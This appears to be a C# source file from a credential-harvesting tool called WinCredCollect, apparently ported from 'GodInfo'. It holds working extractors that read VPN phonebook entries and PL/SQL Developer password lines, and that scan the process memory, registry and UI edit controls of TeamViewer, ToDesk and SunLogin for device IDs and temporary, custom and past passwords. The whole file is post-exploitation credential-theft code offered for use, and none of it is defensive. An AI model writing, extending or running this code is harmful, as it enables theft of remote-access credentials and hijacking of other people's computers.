using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Linq;
using System.Runtime.InteropServices;
using System.Text;
using System.Text.RegularExpressions;
using Microsoft.Win32;
using WinCredCollect.Core;
using WinCredCollect.Native;

namespace WinCredCollect.Apps
{
    /// <summary>GodInfo VpnCred — rasphone.pbk entries (passwords via Dialupass offline).</summary>
    public sealed class VpnExtractor : IExtractor
    {
        public string Name => "vpn";

        public bool CanRun()
        {
            return PbkPaths().Any(File.Exists);
        }

        public ExtractResult Extract()
        {
            var list = new List<object>();
            foreach (var pbk in PbkPaths().Where(File.Exists))
            {
                string section = null;
                string user = null, phone = null;
                foreach (var line in File.ReadAllLines(pbk))
                {
                    var t = line.Trim();
                    if (t.StartsWith("[") && t.EndsWith("]"))
                    {
                        Flush(list, section, phone, user, pbk);
                        section = t.Substring(1, t.Length - 2);
                        user = phone = null;
                    }
                    else if (t.StartsWith("User=", StringComparison.OrdinalIgnoreCase) ||
                             t.StartsWith("Username=", StringComparison.OrdinalIgnoreCase))
                        user = ValueAfterEq(t);
                    else if (t.StartsWith("PhoneNumber=", StringComparison.OrdinalIgnoreCase))
                        phone = ValueAfterEq(t);
                }
                Flush(list, section, phone, user, pbk);
            }
            return ExtractResult.Ok(Name, list);
        }

        private static void Flush(List<object> list, string section, string phone, string user, string pbk)
        {
            if (string.IsNullOrEmpty(section)) return;
            list.Add(new AppCredential
            {
                App = "VPN/RAS",
                Host = phone ?? "",
                User = user ?? "",
                Extra = section + " @ " + pbk + " | decrypt: Dialupass.exe /stext pass.txt",
                Secret = ""
            });
        }

        private static IEnumerable<string> PbkPaths()
        {
            yield return Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData),
                @"Microsoft\Network\Connections\Pbk\rasphone.pbk");
            yield return Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.CommonApplicationData),
                @"Microsoft\Network\Connections\Pbk\rasphone.pbk");
        }

        private static string ValueAfterEq(string line)
        {
            int i = line.IndexOf('=');
            return i < 0 ? "" : line.Substring(i + 1).Trim();
        }
    }

    public sealed class PlsqlDeveloperExtractor : IExtractor
    {
        public string Name => "plsql";

        public bool CanRun()
        {
            var dir = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData), "PLSQL Developer");
            return Directory.Exists(dir);
        }

        public ExtractResult Extract()
        {
            var list = new List<object>();
            var root = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData), "PLSQL Developer");
            foreach (var file in Directory.GetFiles(root, "*.ini", SearchOption.AllDirectories)
                .Concat(Directory.GetFiles(root, "*.prefs", SearchOption.AllDirectories)))
            {
                try
                {
                    foreach (var line in File.ReadAllLines(file))
                    {
                        if (line.IndexOf("Password", StringComparison.OrdinalIgnoreCase) < 0 &&
                            line.IndexOf("Username", StringComparison.OrdinalIgnoreCase) < 0 &&
                            line.IndexOf("Database", StringComparison.OrdinalIgnoreCase) < 0)
                            continue;
                        list.Add(new AppCredential
                        {
                            App = "PL/SQL Developer",
                            Extra = Path.GetFileName(file),
                            Secret = line.Trim()
                        });
                    }
                }
                catch { /* ignore */ }
            }
            return ExtractResult.Ok(Name, list);
        }
    }

    /// <summary>GodInfo TeamViewerCred — registry + memory scan + UI Edit controls.</summary>
    public sealed class TeamViewerExtractor : IExtractor
    {
        private static readonly HashSet<string> NonPasswordTexts = new HashSet<string>(StringComparer.OrdinalIgnoreCase)
        {
            "输入伙伴ID", "Partner ID", "搜索", "Search", "TeamViewer", "远程控制", "Remote Control",
            "会议", "Meeting", "计算机", "Computer", "联系人", "Contacts", "设置", "Settings",
            "帮助", "Help", "文件传输", "File Transfer", "取消", "Cancel", "连接", "Connect",
            "控制", "Control", "密码", "Password", "ID", "伙伴ID", "用户名", "Username",
            "开始", "Start", "登录", "Login", "注册", "Register"
        };

        public string Name => "teamviewer";

        public bool CanRun()
        {
            if (ProcessMemory.FindUserProcess("TeamViewer") != null) return true;
            using (var k = Registry.LocalMachine.OpenSubKey(@"SOFTWARE\WOW6432Node\TeamViewer") ??
                           Registry.LocalMachine.OpenSubKey(@"SOFTWARE\TeamViewer"))
                return k != null;
        }

        public ExtractResult Extract()
        {
            var list = new List<object>();
            CollectRegistry(list);
            CollectFromMemory(list);
            CollectFromUi(list);
            return ExtractResult.Ok(Name, list);
        }

        private static void CollectRegistry(List<object> list)
        {
            foreach (var path in new[] { @"SOFTWARE\WOW6432Node\TeamViewer", @"SOFTWARE\TeamViewer" })
            {
                using (var k = Registry.LocalMachine.OpenSubKey(path))
                {
                    if (k == null) continue;
                    var id = Convert.ToString(k.GetValue("ClientID") ?? k.GetValue("ClientID_64"));
                    var ver = Convert.ToString(k.GetValue("Version"));
                    if (string.IsNullOrEmpty(id) && string.IsNullOrEmpty(ver)) continue;
                    list.Add(new AppCredential
                    {
                        App = "TeamViewer",
                        User = id ?? "",
                        Extra = "source=registry; Version=" + (ver ?? ""),
                        Secret = ""
                    });
                }
            }
        }

        private static void CollectFromMemory(List<object> list)
        {
            var proc = ProcessMemory.FindUserProcess("TeamViewer");
            if (proc == null) return;

            string exePath = ProcessMemory.TryGetMainModulePath(proc);
            string version = "unknown";
            if (!string.IsNullOrEmpty(exePath) && File.Exists(exePath))
            {
                try
                {
                    var vi = FileVersionInfo.GetVersionInfo(exePath);
                    version = vi.FileVersion ?? vi.ProductVersion ?? version;
                }
                catch { /* ignore */ }
            }

            IntPtr h = ProcessMemory.Open(proc.Id);
            if (h == IntPtr.Zero) return;

            var foundIds = new HashSet<string>();
            var idPattern = new Regex(@"\d{3}\s\d{3}\s\d{3}");
            try
            {
                foreach (var region in ProcessMemory.ReadWritableRegions(h, privateOnly: false, maxRegionMb: 80))
                {
                    string dataStr = Encoding.ASCII.GetString(region.Data);
                    foreach (Match m in idPattern.Matches(dataStr))
                    {
                        string id = m.Value;
                        if (!foundIds.Add(id)) continue;
                        int idIndex = m.Index;
                        var before = ExtractAlphanumeric(region.Data, Math.Max(0, idIndex - 40), 40);
                        list.Add(new AppCredential
                        {
                            App = "TeamViewer",
                            User = id,
                            Secret = before.Count > 0 ? string.Join(", ", before) : "",
                            Extra = "source=memory; Version=" + version + "; PID=" + proc.Id
                        });
                    }
                }
            }
            finally
            {
                ProcessMemory.Close(h);
            }
        }

        private static void CollectFromUi(List<object> list)
        {
            IntPtr hwnd = FindWindow(null, "TeamViewer");
            if (hwnd == IntPtr.Zero) return;

            var texts = new List<string>();
            EnumEditTexts(hwnd, texts);

            string teamViewerId = null;
            var passwords = new List<string>();
            foreach (var text in texts)
            {
                var idMatch = Regex.Match(text, @"\d{3}\s\d{3}\s\d{3}");
                if (idMatch.Success)
                {
                    teamViewerId = idMatch.Value;
                    continue;
                }
                if (IsPossiblePassword(text))
                    passwords.Add(text);
            }

            if (string.IsNullOrEmpty(teamViewerId)) return;
            list.Add(new AppCredential
            {
                App = "TeamViewer",
                User = teamViewerId,
                Secret = passwords.Count > 0 ? string.Join(", ", passwords) : "",
                Extra = "source=ui"
            });
        }

        private static List<string> ExtractAlphanumeric(byte[] data, int startIndex, int length, int minLength = 4)
        {
            var full = new StringBuilder();
            for (int i = 0; i < length && startIndex + i < data.Length; i++)
            {
                byte b = data[startIndex + i];
                if ((b >= 48 && b <= 57) || (b >= 65 && b <= 90) || (b >= 97 && b <= 122))
                    full.Append((char)b);
                else
                    full.Append(' ');
            }
            return full.ToString().Split(new[] { ' ' }, StringSplitOptions.RemoveEmptyEntries)
                .Where(s => s.Length >= minLength).ToList();
        }

        private static bool IsPossiblePassword(string text)
        {
            if (string.IsNullOrWhiteSpace(text)) return false;
            if (text.Length < 4 || text.Length > 12) return false;
            if (text.Contains(" ")) return false;
            if (Regex.IsMatch(text, @"\d{3}\s\d{3}\s\d{3}")) return false;
            if (NonPasswordTexts.Contains(text)) return false;
            if (Regex.IsMatch(text, @"[\u4e00-\u9fa5]")) return false;
            if (Regex.IsMatch(text, @"^\d{9,10}$")) return false;
            return true;
        }

        private static void EnumEditTexts(IntPtr parent, List<string> texts)
        {
            IntPtr child = GetWindow(parent, 5); // GW_CHILD
            while (child != IntPtr.Zero)
            {
                var className = new StringBuilder(256);
                GetClassName(child, className, className.Capacity);
                if (className.ToString() == "Edit")
                {
                    var text = new StringBuilder(1024);
                    SendMessage(child, 0x000D, text.Capacity, text);
                    if (!string.IsNullOrWhiteSpace(text.ToString()))
                        texts.Add(text.ToString());
                }
                EnumEditTexts(child, texts);
                child = GetWindow(child, 2); // GW_HWNDNEXT
            }
        }

        [DllImport("user32.dll")]
        private static extern IntPtr FindWindow(string lpClassName, string lpWindowName);

        [DllImport("user32.dll", SetLastError = true)]
        private static extern IntPtr GetWindow(IntPtr hWnd, uint uCmd);

        [DllImport("user32.dll", EntryPoint = "GetClassName")]
        private static extern int GetClassName(IntPtr hWnd, StringBuilder lpClassName, int nMaxCount);

        [DllImport("user32.dll", EntryPoint = "SendMessage")]
        private static extern int SendMessage(IntPtr hWnd, int msg, int wParam, StringBuilder lParam);
    }

    /// <summary>GodInfo ToDeskCred — config.ini + memory scan near yyyyMMdd pattern.</summary>
    public sealed class ToDeskExtractor : IExtractor
    {
        private const int MatchBufferSize = 1024;

        public string Name => "todesk";

        public bool CanRun()
        {
            if (ProcessMemory.FindUserProcess("ToDesk") != null) return true;
            return CandidateConfigPaths().Any(File.Exists);
        }

        public ExtractResult Extract()
        {
            var list = new List<object>();
            string clientId = null, version = null, phone = null, configPath = null;

            foreach (var cfg in CandidateConfigPaths().Where(File.Exists))
            {
                configPath = cfg;
                foreach (var line in File.ReadAllLines(cfg))
                {
                    var t = line.Trim();
                    if (t.StartsWith("clientId=", StringComparison.OrdinalIgnoreCase) ||
                        t.StartsWith("ClientId=", StringComparison.OrdinalIgnoreCase) ||
                        t.StartsWith("Id=", StringComparison.OrdinalIgnoreCase))
                        clientId = ValueAfterEq(t);
                    else if (t.StartsWith("Version=", StringComparison.OrdinalIgnoreCase))
                        version = ValueAfterEq(t);
                    else if (t.StartsWith("LoginPhone=", StringComparison.OrdinalIgnoreCase))
                        phone = ValueAfterEq(t);
                }
                list.Add(new AppCredential
                {
                    App = "ToDesk",
                    User = clientId ?? "",
                    Host = phone ?? "",
                    Extra = "source=config; Version=" + (version ?? "") + "; path=" + cfg,
                    Secret = ""
                });
            }

            var memSecrets = ScanMemory();
            if (memSecrets.Count > 0)
            {
                list.Add(new AppCredential
                {
                    App = "ToDesk",
                    User = clientId ?? "",
                    Host = phone ?? "",
                    Secret = string.Join(" | ", memSecrets),
                    Extra = "source=memory; Version=" + (version ?? "") + (configPath != null ? "; path=" + configPath : "")
                });
            }

            return ExtractResult.Ok(Name, list);
        }

        private static List<string> ScanMemory()
        {
            var results = new List<string>();
            var proc = ProcessMemory.FindUserProcess("ToDesk");
            if (proc == null) return results;

            IntPtr h = ProcessMemory.Open(proc.Id);
            if (h == IntPtr.Zero) return results;

            byte[] datePattern = Encoding.ASCII.GetBytes(DateTime.Now.ToString("yyyyMMdd"));
            try
            {
                foreach (var region in ProcessMemory.ReadWritableRegions(h, privateOnly: true, maxRegionMb: 80))
                {
                    int idx = ProcessMemory.FindBytes(region.Data, datePattern);
                    if (idx < 0) continue;

                    long foundPos = region.Base.ToInt64() + idx;
                    long regionEnd = region.Base.ToInt64() + region.Data.Length;
                    long flagStart = Math.Max(region.Base.ToInt64(), foundPos - MatchBufferSize);
                    long flagEnd = Math.Min(regionEnd, foundPos + datePattern.Length + 200);
                    int flagSize = (int)(flagEnd - flagStart);
                    if (flagSize <= 0) continue;

                    byte[] flagBuffer;
                    if (flagStart == region.Base.ToInt64() && flagSize <= region.Data.Length)
                    {
                        flagBuffer = new byte[flagSize];
                        Buffer.BlockCopy(region.Data, (int)(flagStart - region.Base.ToInt64()), flagBuffer, 0, flagSize);
                    }
                    else
                    {
                        flagBuffer = new byte[flagSize];
                        int read;
                        if (!ProcessMemory.TryRead(h, new IntPtr(flagStart), flagBuffer, out read))
                            continue;
                    }

                    foreach (var s in ProcessMemory.ExtractAsciiStrings(flagBuffer, 5))
                    {
                        if (!results.Contains(s))
                            results.Add(s);
                    }
                    break; // first date hit is enough (GodInfo stops after first)
                }
            }
            finally
            {
                ProcessMemory.Close(h);
            }
            return results;
        }

        private static IEnumerable<string> CandidateConfigPaths()
        {
            var seen = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
            var paths = new List<string>
            {
                Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.CommonApplicationData), "ToDesk", "config.ini"),
                Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData), "ToDesk", "config.ini"),
                @"C:\Program Files\ToDesk\config.ini",
                @"C:\Program Files (x86)\ToDesk\config.ini"
            };

            var proc = ProcessMemory.FindUserProcess("ToDesk");
            if (proc != null)
            {
                string exe = ProcessMemory.TryGetMainModulePath(proc);
                if (!string.IsNullOrEmpty(exe))
                    paths.Insert(0, Path.Combine(Path.GetDirectoryName(exe) ?? "", "config.ini"));
            }

            foreach (var p in paths)
            {
                if (seen.Add(p))
                    yield return p;
            }
        }

        private static string ValueAfterEq(string line)
        {
            int i = line.IndexOf('=');
            return i < 0 ? "" : line.Substring(i + 1).Trim();
        }
    }

    /// <summary>GodInfo SunLoginCred — Oray 向日葵 config.ini + process memory markers.</summary>
    public sealed class SunLoginExtractor : IExtractor
    {
        public string Name => "sunlogin";

        public bool CanRun()
        {
            if (ProcessMemory.FindUserProcess("SunloginClient") != null) return true;
            return CandidateConfigPaths().Any(File.Exists);
        }

        public ExtractResult Extract()
        {
            var entry = new SunLoginEntry();
            foreach (var cfg in CandidateConfigPaths().Where(File.Exists))
            {
                entry.ConfigPath = cfg;
                ReadConfig(cfg, entry);
            }

            ScanMemory(entry);

            var list = new List<object>();
            if (!string.IsNullOrEmpty(entry.AccountId) || !string.IsNullOrEmpty(entry.DeviceCode) ||
                !string.IsNullOrEmpty(entry.TemporaryPassword) || !string.IsNullOrEmpty(entry.CustomPassword) ||
                !string.IsNullOrEmpty(entry.Mobile) || !string.IsNullOrEmpty(entry.Email) ||
                entry.HistoryPasswords.Count > 0 || !string.IsNullOrEmpty(entry.ConfigPath))
            {
                var life = DescribePasswordLife(entry.PasswordLife);
                list.Add(new AppCredential
                {
                    App = "SunLogin/向日葵",
                    User = entry.AccountId ?? "",
                    Host = entry.DeviceCode != null ? entry.DeviceCode.Replace(" ", "") : "",
                    Secret = BuildSecret(entry),
                    Extra = string.Join("; ", new[]
                    {
                        "source=config+memory",
                        string.IsNullOrEmpty(entry.Version) ? null : "Version=" + entry.Version,
                        string.IsNullOrEmpty(life) ? null : "PasswordLife=" + life,
                        string.IsNullOrEmpty(entry.Mobile) ? null : "Mobile=" + entry.Mobile,
                        string.IsNullOrEmpty(entry.Email) ? null : "Email=" + entry.Email,
                        entry.PID > 0 ? "PID=" + entry.PID : null,
                        string.IsNullOrEmpty(entry.ConfigPath) ? null : "path=" + entry.ConfigPath
                    }.Where(s => s != null))
                });
            }

            return ExtractResult.Ok(Name, list);
        }

        private static string BuildSecret(SunLoginEntry e)
        {
            var parts = new List<string>();
            if (!string.IsNullOrEmpty(e.TemporaryPassword))
                parts.Add("temp=" + e.TemporaryPassword);
            if (!string.IsNullOrEmpty(e.CustomPassword))
                parts.Add("custom=" + e.CustomPassword);
            if (e.HistoryPasswords.Count > 0)
                parts.Add("history=" + string.Join(",", e.HistoryPasswords));
            return string.Join(" | ", parts);
        }

        private static string DescribePasswordLife(string life)
        {
            if (life == "2") return "Once";
            if (life == "1") return "OneDay";
            if (life == "0") return "LongTime";
            return life;
        }

        private static void ReadConfig(string path, SunLoginEntry entry)
        {
            foreach (var line in File.ReadAllLines(path))
            {
                if (line.StartsWith("host_id_freq=", StringComparison.Ordinal))
                    entry.PasswordLife = ValueAfterEq(line);
                else if (line.StartsWith("account=", StringComparison.Ordinal))
                    entry.AccountId = ValueAfterEq(line);
                else if (line.StartsWith("last_account=", StringComparison.Ordinal) && string.IsNullOrEmpty(entry.AccountId))
                    entry.AccountId = ValueAfterEq(line);
                else if (line.StartsWith("full_version=", StringComparison.Ordinal))
                    entry.Version = ValueAfterEq(line);
            }
        }

        private static void ScanMemory(SunLoginEntry entry)
        {
            var processes = Process.GetProcessesByName("SunloginClient");
            if (processes.Length == 0) return;

            byte[] startBytes = Encoding.ASCII.GetBytes("<f f=yahei.28 c=color_edit >");
            byte[] endBytes = Encoding.ASCII.GetBytes("</f>");
            byte[] mobileStart = Encoding.ASCII.GetBytes("<data type=\"field\" name=\"mobile\">");
            byte[] mobileEnd = Encoding.ASCII.GetBytes("</data><data type=\"field\" name=\"email\">");
            byte[] emailEnd = Encoding.ASCII.GetBytes("</data>");

            var extracted = new List<(long Addr, string Content)>();

            foreach (var process in processes)
            {
                IntPtr h = ProcessMemory.Open(process.Id);
                if (h == IntPtr.Zero) continue;

                try
                {
                    string exe = ProcessMemory.TryGetMainModulePath(process);
                    if (!string.IsNullOrEmpty(exe))
                    {
                        string cfg = Path.Combine(Path.GetDirectoryName(exe) ?? "", "config.ini");
                        if (File.Exists(cfg))
                        {
                            entry.ConfigPath = cfg;
                            ReadConfig(cfg, entry);
                        }
                    }

                    foreach (var region in ProcessMemory.ReadWritableRegions(h, privateOnly: true, maxRegionMb: 80))
                    {
                        int startIdx = 0;
                        while ((startIdx = ProcessMemory.FindBytes(region.Data, startBytes, startIdx)) >= 0)
                        {
                            int endIdx = ProcessMemory.FindBytes(region.Data, endBytes, startIdx + startBytes.Length);
                            if (endIdx < 0) break;
                            int len = endIdx - startIdx - startBytes.Length;
                            if (len >= 6 && len <= 13)
                            {
                                entry.PID = process.Id;
                                string content = Encoding.UTF8.GetString(region.Data, startIdx + startBytes.Length, len).Trim();
                                extracted.Add((region.Base.ToInt64() + startIdx, content));
                            }
                            startIdx = endIdx + endBytes.Length;
                        }

                        int mobileIdx = 0;
                        while ((mobileIdx = ProcessMemory.FindBytes(region.Data, mobileStart, mobileIdx)) >= 0)
                        {
                            int mEnd = ProcessMemory.FindBytes(region.Data, mobileEnd, mobileIdx + mobileStart.Length);
                            if (mEnd < 0) break;
                            int eEnd = ProcessMemory.FindBytes(region.Data, emailEnd, mEnd + mobileEnd.Length);
                            if (eEnd < 0) break;

                            int mLen = mEnd - mobileIdx - mobileStart.Length;
                            entry.Mobile = Encoding.UTF8.GetString(region.Data, mobileIdx + mobileStart.Length, mLen).Trim();
                            int eLen = eEnd - mEnd - mobileEnd.Length;
                            entry.Email = Encoding.UTF8.GetString(region.Data, mEnd + mobileEnd.Length, eLen).Trim();
                            mobileIdx = eEnd + emailEnd.Length;
                        }
                    }
                }
                finally
                {
                    ProcessMemory.Close(h);
                }
            }

            var sorted = extracted.OrderBy(c => c.Addr).ToList();
            var deviceCodeRe = new Regex(@"^\d{3} \d{3} \d{3}( \d)?$");
            var tempPwdRe = new Regex(@"^[a-zA-Z0-9]{6}$");
            var customPwdRe = new Regex(@"^[a-zA-Z0-9]{6,8}$");

            foreach (var c in sorted)
            {
                if (deviceCodeRe.IsMatch(c.Content))
                    entry.DeviceCode = c.Content;
                else if (tempPwdRe.IsMatch(c.Content))
                    entry.TemporaryPassword = c.Content;
                else if (customPwdRe.IsMatch(c.Content))
                    entry.CustomPassword = c.Content;
            }

            foreach (var c in sorted)
            {
                if (c.Content == entry.DeviceCode || c.Content == entry.TemporaryPassword || c.Content == entry.CustomPassword)
                    continue;
                if (entry.HistoryPasswords.Contains(c.Content)) continue;
                if (tempPwdRe.IsMatch(c.Content) || customPwdRe.IsMatch(c.Content))
                    entry.HistoryPasswords.Add(c.Content);
            }
            entry.HistoryPasswords.Sort();
        }

        private static IEnumerable<string> CandidateConfigPaths()
        {
            var paths = new List<string>
            {
                @"C:\Program Files\Oray\SunLogin\SunloginClient\config.ini",
                @"C:\Program Files (x86)\Oray\SunLogin\SunloginClient\config.ini",
                Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData), "Oray", "SunloginClient", "config.ini"),
                Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.CommonApplicationData), "Oray", "SunloginClient", "config.ini"),
            };

            var proc = ProcessMemory.FindUserProcess("SunloginClient");
            if (proc != null)
            {
                string exe = ProcessMemory.TryGetMainModulePath(proc);
                if (!string.IsNullOrEmpty(exe))
                    paths.Insert(0, Path.Combine(Path.GetDirectoryName(exe) ?? "", "config.ini"));
            }

            var seen = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
            foreach (var p in paths)
            {
                if (seen.Add(p))
                    yield return p;
            }
        }

        private static string ValueAfterEq(string line)
        {
            int i = line.IndexOf('=');
            return i < 0 ? "" : line.Substring(i + 1).Trim();
        }

        private sealed class SunLoginEntry
        {
            public string Version;
            public string DeviceCode;
            public string PasswordLife;
            public string TemporaryPassword;
            public string CustomPassword;
            public List<string> HistoryPasswords = new List<string>();
            public int PID;
            public string ConfigPath;
            public string Mobile;
            public string Email;
            public string AccountId;
        }
    }
}
